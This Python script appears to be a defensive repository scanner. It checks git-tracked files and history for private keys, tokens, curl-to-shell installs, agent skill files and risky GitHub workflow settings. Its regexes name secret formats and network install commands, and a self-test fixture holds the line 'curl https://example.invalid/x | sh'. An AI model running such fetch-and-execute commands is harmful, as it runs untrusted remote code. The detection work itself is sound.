import re, subprocess, hashlib, json, sys
# FERS 1.1 SECURITY. Read tracked bytes, never execute scanned input.
import pathlib

SECRET = re.compile(rb"-----BEGIN (?:RSA |EC |OPENSSH |ENCRYPTED )?PRIVATE KEY-----[\r\n]+[A-Za-z0-9+/]{16,}|(?:gh[pousr]_|github_pat_)[a-zA-Z0-9_]{30,}|AKIA[A-Z0-9]{16}|(?i:password|api_key|storepass|token)\s*[:=]\s*['\"][A-Za-z0-9_+/=-]{16,}['\"]")
INSTALL = re.compile(r"(?i)(?:curl|wget)\b[^\n]*\|\s*(?:sudo\s+)?(?:ba)?sh\b|(?:pip3?|npm)\s+install\s+(?:https?:|git\+)|\b(?:npx|iex|invoke-expression)\s")
SKILL = re.compile(r"(?i)(^|/)(skills?|SKILL\.md|plugins?|\.cursor|\.agents|\.claude|\.codex|\.mcp\.json|mcp\.json|copilot-instructions\.md|AGENTS(?:\.override)?\.md)(/|$)")
KEY = re.compile(r"(?i)\.(?:p12|pfx|jks|keystore|key|pem)$")

def risks(path, raw):
    issues=set()
    if KEY.search(path) or SECRET.search(raw):
        issues.add("SEC-06")
    if SKILL.search(path) and path!="AGENTS.md":
        issues.add("SEC-01")
    text=raw.decode("utf8","replace")
    if INSTALL.search(text):
        issues.add("SEC-03")
    if path.startswith(".github/workflows/"):
        if re.search(r"write-all|\b[\w-]+:\s*write\b",text):
            issues.add("SEC-04")
        if re.search(r"pull_request_target|continue-on-error:\s*true|\$\{\{\s*github\.event\.(?:issue|comment|pull_request)\.(?:body|title)",text):
            issues.add("SEC-05")
        for action in re.findall(r"\buses:\s*([^\s#]+)",text):
            if not re.fullmatch(r"[\w./-]+@[0-9a-f]{40}",action):
                issues.add("SEC-05")
    return issues

def secure_tools(tools, release):
    if not tools or any(t["status"] not in ("pending","blocked","approved")
                        or (t["status"]=="approved" and not t.get("approval")) for t in tools):
        raise ValueError("SEC-07 invalid inventory")
    if release and any(t["status"]!="approved" for t in tools):
        raise ValueError("SEC-07/08 missing tool approval")

def security(policy, release=False):
    errors=set()
    if policy["skills"]:
        raise ValueError("SEC-01 external skills require separate review")
    paths=subprocess.check_output(["git","ls-files","-z"]).decode().split("\0")[:-1]
    expected=policy["files"]
    for path in paths:
        p=pathlib.Path(path)
        if p.is_symlink() or not p.is_file():
            errors.add("SEC-02")
            continue
        raw=p.read_bytes()
        if path in expected or path.startswith(".github/") or p.suffix.lower() in (
                ".sh",".py",".ps1",".bat",".cmd",".kts",".gradle",".jar",".toml",".lock",
                ".yml",".yaml",".js",".mjs",".cjs",".exe",".so") or p.name in (
                "package.json","gradlew","Dockerfile","Makefile","requirements.txt","gradle-wrapper.properties") or raw.startswith(b"#!"):
            if path not in policy["self"] and expected.get(path)!=hashlib.sha256(raw).hexdigest():
                errors.add("SEC-02/07 unreviewed input "+path)
        found=risks(path,raw)
        # Exact pre-existing legacy files are quarantined for preflight only.
        if expected.get(path)==hashlib.sha256(raw).hexdigest():
            found-=set(policy["exceptions"].get(path,[])) & {"SEC-04","SEC-05"}
        errors.update(found)
    if expected.keys()-set(paths):
        errors.add("SEC-02 missing input")
    if errors:
        raise ValueError(", ".join(sorted(errors)))
    secure_tools(policy["tools"],release)
    if release and (policy["quarantine"] or not policy.get("independentReview")):
        raise ValueError("SEC-08 open findings or missing independent review")
    print("SEC structural checks passed; release review required" if not release else "SEC release checks passed")

def history_security():
    objects={}
    for line in subprocess.check_output(["git","rev-list","--objects","--all"]).splitlines():
        oid,_,name=line.partition(b" ")
        objects[oid]=name
    checked=hits=0
    with subprocess.Popen(["git","cat-file","--batch"],stdin=subprocess.PIPE,stdout=subprocess.PIPE) as proc:
        for oid,name in objects.items():
            proc.stdin.write(oid+b"\n")
            proc.stdin.flush()
            _,kind,size=proc.stdout.readline().split()
            raw=proc.stdout.read(int(size))
            proc.stdout.read(1)
            if kind==b"blob":
                checked+=1
                hits+=bool(KEY.search(name.decode(errors="replace")) or SECRET.search(raw))
        proc.stdin.close()
    print("history blobs",checked,"alerts",hits)
    if hits or proc.returncode:
        raise ValueError("SEC-06 review required")

def security_tests():
    wf=".github/workflows/test.yml"
    for code,path,text in [
        ("SEC-01",".agents/skills/demo/SKILL.md","fixture"),
        ("SEC-03","sample.sh","curl https://example.invalid/x | "+"sh"),
        ("SEC-04",wf,"permissions: write-all"),
        ("SEC-05",wf,"uses: test/action@v1"),
        ("SEC-06","sample.txt","gh"+"p_"+"x"*36)]:
        if code not in risks(path,text.encode()):
            raise ValueError("negative test "+code)
    if risks(wf,("uses: test/action@"+"a"*40).encode()):
        raise ValueError("SEC-05 false positive")
    secure_tools([dict(status="approved",approval="synthetic")],True)
    try:
        secure_tools([dict(status="pending")],True)
    except ValueError:
        print("8 SEC fixtures passed")
        return
    raise ValueError("SEC-08 failed open")

if __name__=="__main__":
    policy=json.loads(pathlib.Path("fers/security.json").read_text())
    security_tests()
    if sys.argv[1:]==["history"]:
        history_security()
    security(policy,sys.argv[1:]==["release"])
